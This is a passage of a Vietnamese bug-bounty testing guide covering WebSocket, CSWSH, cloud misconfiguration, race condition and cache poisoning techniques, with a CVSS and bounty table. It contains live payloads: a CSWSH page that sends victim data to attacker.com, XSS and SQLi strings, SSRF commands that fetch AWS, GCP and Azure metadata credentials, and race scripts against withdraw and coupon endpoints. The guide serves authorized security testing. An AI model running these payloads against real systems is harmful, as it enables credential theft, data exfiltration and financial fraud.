    print(f"Delta:          {delta:.2f}ms")

    # Kiểm ý nghĩa thống kê.
    if abs(delta) > max(statistics.stdev(valid_times), statistics.stdev(invalid_times)) * 1000 * 2:
        print("STATISTICALLY SIGNIFICANT timing difference detected")
    else:
        print("Difference within noise range")
```

<a id="7-websocket-security-testing"></a>

## 7. WebSocket

<a id="manual-testing"></a>

### Kiểm tra thủ công

Kiểm tra cả lúc bắt tay kết nối lẫn quyền của từng message/channel sau khi kết nối đã mở.

```javascript
// Kết nối endpoint WebSocket.
const ws = new WebSocket('wss://target.com/ws');

ws.onopen = () => {
    console.log('Connected');

    // Test 1: gửi message không có phiên xác thực.
    // Không kèm cookie phiên thì chức năng có còn được phép ngoài dự kiến không?
    ws.send(JSON.stringify({action: "getProfile"}));

    // Test 2: đối chiếu quyền đăng ký kênh của tài khoản thử khác.
    ws.send(JSON.stringify({action: "subscribe", channel: "user_VICTIM_ID"}));
    ws.send(JSON.stringify({action: "subscribe", channel: "admin_notifications"}));

    // Test 3: payload message có bị xử lý như mã ở giao diện người nhận không?
    ws.send(JSON.stringify({message: "<img src=x onerror=alert(document.domain)>"}));

    // Test 4: tham số có tới truy vấn SQL theo cách không an toàn không?
    ws.send(JSON.stringify({action: "search", query: "' OR 1=1--"}));

    // Test 5: thử quyền gọi action quản trị bằng tài khoản hạn chế.
    ws.send(JSON.stringify({action: "admin.listUsers"}));
    ws.send(JSON.stringify({action: "admin.deleteUser", userId: "victim"}));
};

ws.onmessage = (event) => {
    console.log('Received:', event.data);
};
```

<a id="command-line-testing"></a>

### Công cụ dòng lệnh

```bash
# Thiếu wscat thì ví dụ cài bằng npm install -g wscat.

# Test 1: kết nối không cookie để đối chiếu yêu cầu auth.
wscat -c "wss://target.com/ws"

# Test 2: kiểm xác thực Origin.
wscat -c "wss://target.com/ws" -H "Origin: https://evil.com"
# Kết nối từ Origin ngoài là tín hiệu CSWSH; cần chứng minh browser kèm phiên và đọc/gửi dữ liệu được.

# Test 3: giới hạn tốc độ.
# Đối chiếu giới hạn message trong mức tải được chương trình cho phép.
python3 -c "
import websocket, json, time
ws = websocket.create_connection('wss://target.com/ws')
for i in range(1000):
    ws.send(json.dumps({'message': f'spam_{i}'}))
print('Sent 1000 messages -- check if any rate limiting triggered')
ws.close()
"

# Test 4: giới hạn kích thước message.
python3 -c "
import websocket
ws = websocket.create_connection('wss://target.com/ws')
ws.send('A' * 10000000)  # Mẫu message 10 MB của nguồn dùng để xem xử lý giới hạn, không mặc định được phép gây sập.
ws.close()
"
```

<a id="cross-site-websocket-hijacking-cswsh"></a>

### Chiếm phiên WebSocket từ website khác (CSWSH)

Cần xác nhận trình duyệt nạn nhân mang thông tin phiên vào kết nối và origin ngoài được chấp nhận; thử bằng client dòng lệnh chỉ là bước đầu.

```html
<!-- Trang thử do người kiểm soát lưu; đối chiếu WebSocket có xác minh Origin không.
     Khi nạn nhân mở trang này, dữ liệu từ kết nối WebSocket của họ có thể bị gửi ra ngoài. -->
<script>
var ws = new WebSocket('wss://target.com/ws');
// Browser có thể tự gửi cookie theo chính sách phiên; cần xác nhận bối cảnh thật.

ws.onopen = function() {
    ws.send(JSON.stringify({action: "getProfile"}));
};

ws.onmessage = function(event) {
    // Đối chiếu dữ liệu được trả về bằng kênh thử đã kiểm soát.
    fetch('https://attacker.com/log?data=' + encodeURIComponent(event.data));
};
</script>
```

<a id="8-cloud-misconfigurations"></a>

## 8. Cấu hình cloud sai

<a id="aws"></a>

### AWS

```bash
# Liệt kê và kiểm quyền bucket S3.
aws s3 ls s3://TARGET-bucket --no-sign-request 2>/dev/null
aws s3 ls s3://TARGET-bucket --no-sign-request --recursive | head -50
aws s3 cp s3://TARGET-bucket/interesting-file.txt /tmp/ --no-sign-request

# Các mẫu tên bucket thường gặp.
for prefix in TARGET TARGET-dev TARGET-staging TARGET-prod TARGET-backup TARGET-logs TARGET-assets TARGET-uploads TARGET-data; do
  aws s3 ls "s3://$prefix" --no-sign-request 2>/dev/null && echo "OPEN: $prefix"
done

# Chỉ thử ghi S3 khi hoạt động đó được scope cho phép.
echo "bugbounty-test" > /tmp/test.txt
aws s3 cp /tmp/test.txt "s3://TARGET-bucket/bugbounty-proof.txt" --no-sign-request
# Ghi ẩn danh thành công là bằng chứng quyền ghi; mức nghiêm trọng phụ thuộc dữ liệu/tác động.

# Cấu hình Cognito User Pool.
# Nếu có User Pool ID và Client ID từ source JS thì đối chiếu cấu hình thực tế.
aws cognito-idp sign-up \
  --client-id CLIENT_ID \
  --username attacker@test.com \
  --password 'P@ssw0rd123!' \
  --region us-east-1
# Đăng ký không cần admin có thể là thiết kế; chỉ là lỗi nếu trái chính sách/quyền yêu cầu.

# URL Lambda Function có thể public; kiểm điều kiện auth.
curl -s "https://FUNCTION_ID.lambda-url.REGION.on.aws/"
# Đối chiếu các method và path.

# Metadata EC2 qua giả thuyết SSRF.
# IMDSv1 không cần token theo cơ chế giao thức.
curl http://169.254.169.254/latest/meta-data/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME
# Phản hồi có thể chứa credential AWS tạm gồm AccessKeyId, SecretAccessKey và Token.

# IMDSv2 cần token; SSRF phải kiểm soát đúng method/header và đi qua các bảo vệ thì mới lấy được.
TOKEN=$(curl -X PUT http://169.254.169.254/latest/api/token -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/ -H "X-aws-ec2-metadata-token: $TOKEN"

# Đối chiếu credential AWS trong phạm vi đã được cấp phép.
export AWS_ACCESS_KEY_ID=AKIA...
export AWS_SECRET_ACCESS_KEY=...
export AWS_SESSION_TOKEN=...  # Nếu là credential tạm thì cần đủ session token tương ứng.
aws sts get-caller-identity  # Xác định danh tính đang có.
aws s3 ls                    # Đối chiếu quyền tài nguyên có thể truy cập.
aws iam list-attached-user-policies --user-name $(aws sts get-caller-identity --query 'Arn' --output text | cut -d'/' -f2)

# Metadata ECS/EKS và ranh giới container; không tự đồng nghĩa thoát container.
curl http://169.254.170.2/v2/credentials/GUID  # Credential task ECS.
curl -s http://169.254.169.254/latest/user-data  # Có thể chứa secret khởi tạo theo cấu hình.
```

<a id="gcp"></a>

### GCP

```bash
# Bucket storage mở ngoài dự kiến.
curl -s "https://storage.googleapis.com/TARGET-bucket/"
gsutil ls gs://TARGET-bucket/ 2>/dev/null
# XML listing cho biết có thể liệt kê bucket; quyền đọc/ghi cần kiểm riêng.

# Firebase Realtime Database cấu hình quyền quá rộng.
curl -s "https://TARGET.firebaseio.com/.json"
# Nếu nhận dữ liệu thay vì Permission denied, đối chiếu dữ liệu có đáng ra private không.
# Thử quyền ghi chỉ khi được cho phép:
curl -X PUT "https://TARGET.firebaseio.com/test.json" -d '"bugbounty-proof"'

# REST API Firestore.
curl -s "https://firestore.googleapis.com/v1/projects/TARGET_PROJECT/databases/(default)/documents/users"

# Metadata GCP qua SSRF.
curl -H "Metadata-Flavor: Google" http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
curl -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/project/project-id
curl -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# Service account key GCP nếu có nguồn lộ hợp lệ.
gcloud auth activate-service-account --key-file=leaked-key.json
gcloud projects list
gcloud compute instances list
```

<a id="azure"></a>

### Azure

```bash
# Liệt kê blob/container storage.
curl -s "https://TARGET.blob.core.windows.net/CONTAINER?restype=container&comp=list"
# Tên container thường gặp: images, uploads, backups, data, public, assets, logs.

for container in images uploads backups data public assets logs files media documents; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://TARGET.blob.core.windows.net/$container?restype=container&comp=list")
  [ "$STATUS" != "404" ] && echo "$container: $STATUS"
done

# Thu thông tin tenant Azure AD.
curl -s "https://login.microsoftonline.com/TARGET_DOMAIN/.well-known/openid-configuration"
# Trả tenant ID, endpoint token và các flow được hỗ trợ.

# Đối chiếu khả năng nhận diện user Azure AD chưa xác thực.
# Một số endpoint có tín hiệu tài khoản tồn tại:
curl -s -X POST "https://login.microsoftonline.com/common/GetCredentialType" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin@target.com"}'
# Theo ví dụ nguồn, IfExistsResult 0 là tồn tại, 1 là không; phải đối chiếu API thực.

# Metadata Azure qua SSRF.
curl -H "Metadata: true" "http://169.254.169.254/metadata/instance?api-version=2021-02-01"
curl -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
# Có thể trả access token Azure AD của managed identity nếu vượt đủ điều kiện kiểm soát truy cập.

# URL Function App có thể public.
curl -s "https://TARGET-func.azurewebsites.net/api/FUNCTION_NAME"
curl -s "https://TARGET-func.azurewebsites.net/api/FUNCTION_NAME?code=LEAKED_FUNCTION_KEY"
```

<a id="cross-cloud-checks"></a>

### Những điểm dùng chung giữa các cloud

```bash
# Bản ghi DNS giúp nhận diện nhà cung cấp cloud.
dig +short TARGET.com CNAME
dig +short TARGET.com TXT
# Tìm các hậu tố amazonaws.com, cloudfront.net, azurewebsites.net và appspot.com.

# Kiểm các subdomain dịch vụ cloud thường gặp.
for sub in s3 api cdn assets static img upload backup staging dev admin; do
  dig +short "$sub.TARGET.com" 2>/dev/null | head -1
done

# DNS còn trỏ tới tài nguyên đã bỏ, có thể là manh mối takeover.
# CNAME tới dịch vụ bỏ cấp phát cần kiểm điều kiện đăng ký tài nguyên, không tự claim khi chưa được phép.
# Ví dụ hậu tố S3, Heroku, Ghost hoặc Azure Websites trong dữ liệu nguồn.
dig +short expired-sub.TARGET.com CNAME
# CNAME còn nhưng dịch vụ trả 404/NoSuchBucket chỉ là dấu hiệu takeover cần xác minh.
```

<a id="9-race-condition-exploitation"></a>

## 9. Race condition

Lỗi xảy ra khi nhiều thao tác cùng vượt qua một điều kiện vốn chỉ đúng trước khi trạng thái thay đổi. Cần so kết quả cuối với quy tắc nghiệp vụ, thay vì chỉ đếm request thành công.

<a id="single-endpoint-race-toctou"></a>

### Cùng một endpoint: khoảng hở kiểm tra–sử dụng (TOCTOU)

```python
import asyncio
import aiohttp

async def race_request(session, url, data, headers):
    async with session.post(url, json=data, headers=headers) as resp:
        return await resp.json()

async def exploit_race(url, data, headers, n=20):
    """Gửi đồng thời n yêu cầu giống nhau."""
    async with aiohttp.ClientSession() as session:
        tasks = [race_request(session, url, data, headers) for _ in range(n)]
        results = await asyncio.gather(*tasks, return_exceptions=True)
        for i, r in enumerate(results):
            print(f"Request {i}: {r}")

# Ví dụ đối chiếu một coupon có bị dùng nhiều lần ngoài quy tắc không.
asyncio.run(exploit_race(
    url="https://target.com/api/redeem-coupon",
    data={"code": "DISCOUNT50"},
    headers={"Authorization": "Bearer TOKEN"},
    n=20
))

# Ví dụ đối chiếu tổng tiền rút với số dư hợp lệ.
asyncio.run(exploit_race(
    url="https://target.com/api/withdraw",
    data={"amount": 100},
    headers={"Authorization": "Bearer TOKEN"},
    n=10
))
```

<a id="multi-endpoint-race-business-logic"></a>

### Nhiều endpoint cùng thay đổi một trạng thái

```python
import asyncio
import aiohttp

async def race_two_endpoints(token):
    """Cho yêu cầu chuyển tiền và rút tiền chạy cạnh tranh trên cùng một số dư."""
    headers = {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}

    async with aiohttp.ClientSession() as session:
        # Chuẩn bị hai request và giữ trước lúc gửi.
        tasks = [
            session.post("https://target.com/api/transfer",
                        json={"to": "user2", "amount": 500}, headers=headers),
            session.post("https://target.com/api/withdraw",
                        json={"amount": 500}, headers=headers),
        ]
        # Cho chúng bắt đầu gần đồng thời.
        results = await asyncio.gather(*[t.__aenter__() for t in tasks])
        for r in results:
            body = await r.json()
            print(f"{r.status}: {body}")

asyncio.run(race_two_endpoints("YOUR_TOKEN"))
```

<a id="turbo-intruder-burp-suite"></a>

### Turbo Intruder trong Burp Suite

```python
# Script Turbo Intruder để thử tranh chấp.
# Kỹ thuật single-packet giảm độ lệch thời điểm tới backend trong điều kiện hỗ trợ.
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                          concurrentConnections=1,
                          requestsPerConnection=100,
                          pipeline=False)

    # Đưa request vào hàng đợi rồi giữ lại.
    for i in range(20):
        engine.queue(target.req, gate='race')

    # Nhả cùng lúc theo cơ chế single-packet trên HTTP/2 của công cụ.
    engine.openGate('race')

def handleResponse(req, interesting):
    table.add(req)
```

<a id="what-to-race"></a>

### Những thao tác nên đặt giả thuyết

| Thao tác | Sai lệch cần kiểm tra | Tác động |
|---|---|---|
| Dùng coupon/voucher | Dùng nhiều lần vượt giới hạn | Tài chính |
| Like/vote/follow | Tăng số đếm không đúng | Tính toàn vẹn |
| Tải tệp rồi xử lý | Thay nội dung/kích hoạt xử lý giữa các bước kiểm tra | Có thể dẫn tới RCE/XSS nếu đủ chuỗi |
| Cập nhật số dư | Chi vượt số dư hoặc chi hai lần | Tài chính |
| Thưởng mời bạn/giới thiệu | Nhận thưởng nhiều lần | Tài chính |
| Cấp tài nguyên có hạn | Vượt hạn mức | Lạm dụng tài nguyên |
| Đặt lại mật khẩu và đăng nhập | Mật khẩu/phiên cũ vẫn dùng được do tranh chấp trạng thái | Vượt kiểm soát xác thực |

<a id="10-cache-poisoning"></a>

## 10. Cache poisoning

<a id="web-cache-poisoning"></a>

### Đưa nội dung do người gửi điều khiển vào cache dùng chung

```bash
# Bước 1: nhận diện phản hồi có cache.
curl -sI "https://target.com/" | grep -i "cache\|age\|x-cache\|cf-cache"
# Xem X-Cache: HIT, Age: 300 hoặc CF-Cache-Status: HIT.

# Bước 2: tìm header ảnh hưởng body nhưng không tham gia khóa cache.
# Đối chiếu từng header thường gặp:
curl -s "https://target.com/" -H "X-Forwarded-Host: evil.com" | grep "evil.com"
curl -s "https://target.com/" -H "X-Forwarded-Scheme: http" | grep "http://"
curl -s "https://target.com/" -H "X-Original-URL: /admin" | grep "admin"
curl -s "https://target.com/" -H "X-Rewrite-URL: /admin"

# Bước 3: nếu header được phản chiếu, kiểm có lưu phản hồi đó vào cache không.
# Dùng URL cùng khóa cache để theo dõi khi phản hồi thử được cache.
for i in $(seq 1 50); do
  curl -s "https://target.com/page?cachebuster=$RANDOM" \
    -H "X-Forwarded-Host: evil.com" > /dev/null
done

# Bước 4: bằng phiên thử khác, đối chiếu có nhận cùng nội dung đã bị ảnh hưởng không.
curl -s "https://target.com/page" | grep "evil.com"

# Web cache deception: lừa cache lưu dữ liệu private dưới dạng tưởng là tài nguyên tĩnh.
# Thử đường private có hậu tố trông như file tĩnh.
curl -s "https://target.com/api/me/profile.css" -H "Cookie: session=VICTIM"
# Nếu được cache chung, đối chiếu truy cập cùng URL không cookie.
curl -s "https://target.com/api/me/profile.css"  # Phản hồi chứa profile của tài khoản thử khác.
```

<a id="cache-key-normalization-issues"></a>

### Cache và máy chủ gốc chuẩn hóa khóa/đường dẫn khác nhau

```bash
# Các tầng server có thể chuẩn hóa URL khác nhau.
# Đối chiếu cách cache và origin hiểu đoạn đi lùi thư mục:
curl "https://target.com/static/../api/private"
# Cache có thể coi /static/../api/private là tài nguyên tĩnh.
# Origin có thể chuẩn hóa thành /api/private rồi trả dữ liệu riêng.

# Thứ tự query parameter:
curl "https://target.com/page?a=1&b=2"  # Phản hồi được cache.
curl "https://target.com/page?b=2&a=1"  # Hai biến thể dùng cùng khóa cache hay khóa khác nhau?

# Xử lý fragment:
curl "https://target.com/page%23fragment"  # Dấu # được URL-encode.
# Các tầng có thể giải mã ở thời điểm khác nhau.
```

<a id="quick-reference-impact-multipliers"></a>

## Đánh giá yếu tố làm tăng tác động

Khi có finding, hãy trả lời bằng bằng chứng thay vì chọn trước một mức nghiêm trọng:

1. Có nối được với lỗi khác để đạt quyền/dữ liệu mới không?
2. Người dùng nào bị ảnh hưởng và cần tương tác gì?
3. Dữ liệu là tên hồ sơ công khai, PII, dữ liệu tài chính hay secret?
4. Có lặp lại/tự động hóa được không, và điều đó làm tăng quy mô tới đâu?
5. Cơ chế bảo vệ nào thực sự bị vượt?
6. Hậu quả nghiệp vụ là mất doanh thu, sai dữ liệu, rủi ro pháp lý hay tác động khác?

<a id="cvss-quick-scoring-mental-model"></a>

### Bảng CVSS và tiền thưởng tham khảo của bản gốc

Đây là các khoảng ước lượng được tài liệu nêu, **không phải mức chấm hoặc số tiền bảo đảm**. Cần tính CVSS từ điều kiện thực tế và đối chiếu chính sách từng chương trình.

| Tình huống | Khoảng CVSS bản gốc nêu | Khoảng thưởng minh họa |
|---|---|---|
| RCE không cần xác thực | 9.8 | $10K–$100K+ |
| Vượt xác thực thành quản trị viên | 9.1 | $5K–$50K |
| Chuỗi chiếm tài khoản hoàn chỉnh | 8.0–9.0 | $3K–$30K |
| SSRF lấy thông tin xác thực cloud | 7.5–9.0 | $2K–$20K |
| IDOR đọc trái phép nhiều dữ liệu | 7.5–8.5 | $2K–$15K |
| Stored XSS trên domain chính | 6.1–7.5 | $1K–$10K |
| CSRF ở hành động nhạy cảm | 5.0–7.0 | $500–$5K |
| Lộ thông tin | 3.0–5.0 | $200–$2K |
| Self-XSS/tác động thấp | 0–3.0 | $0; bản gốc khuyên không gửi độc lập |
